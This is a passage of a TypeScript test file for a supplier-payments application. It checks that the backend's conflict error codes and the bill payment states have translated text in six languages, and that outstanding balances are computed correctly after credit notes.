	assert.ok(NO_LINK_CHECKS.includes('goods_owned_at_deregistration'));
});

const languages: [string, Record<string, string>][] = Object.entries({ en, ar, ru, zh, hi, es });
const untold = (keys: Iterable<string>) => languages.flatMap(([l, texts]) => [...keys].filter((k) => !texts[k]).map((k) => `${l} ${k}`));

test('Every refusal of the server has its text in every language', () => {
	const src = new URL('../../../backend/src/', import.meta.url);
	const codes = new Set<string>();
	for (const file of (readdirSync(src, { recursive: true }) as string[]).filter((f) => f.endsWith('.rs'))) {
		// Up to its own tests.
		const [code = ''] = readFileSync(new URL(file, src), 'utf8').split('#[cfg(test)]\nmod tests');
		for (const m of code.matchAll(/\bconflict\(\s*"([a-z_0-9]+)"|StatusCode::CONFLICT\s*,\s*(?:code:\s*)?"([a-z_0-9]+)"/g)) codes.add((m[1] ?? m[2])!);
	}
	assert.ok(codes.size > 400, 'the refusals were not found in the source');
	assert.deepEqual(untold([...codes].map((c) => `err.${c}`)), []);
});

test('Every payment state of a bill has its text on the supplier’s pages', () => {
	const rust = readFileSync(new URL('../../../backend/src/supplier_payments.rs', import.meta.url), 'utf8');
	const states = [...rust.match(/let state = match batch[\s\S]*?\};/)![0].matchAll(/=> "([a-z_]+)"/g)].map((m) => m[1]!);
	assert.deepEqual([...new Set(states)].sort(), ['in_progress', 'on_hold', 'paid', 'scheduled', 'unpaid']);
	assert.deepEqual(untold(states.map((s) => `sup.state.${s}`)), []);
	// The supplier's own page is not told of a hold or of a batch not sent.
	assert.deepEqual(untold(['unpaid', 'in_progress', 'paid'].map((s) => `sp.bs.${s}`)), []);
});

test('A supplier sees what the buyer’s statement says is still to be paid', () => {
	const bill = (outstanding: string, state: SupplierBill['state'] = 'unpaid') => ({ currency: 'AED', amount: outstanding, outstanding, state }) as SupplierBill;
	const bills = [bill('1260.00'), bill('735.00'), bill('0.00', 'paid')];
	// An open credit note of 210: 1,785, not the 1,995 of the bills.
	assert.deepEqual(stillOwed({ bills, balances: [{ currency: 'AED', amount: '1785.00' }, { currency: 'USD', amount: '0.00' }] }), [{ currency: 'AED', amount: '1785.00' }]);
	assert.deepEqual(stillOwed({ bills }), [{ currency: 'AED', amount: '1995.00' }], 'a page made before the balances');
});
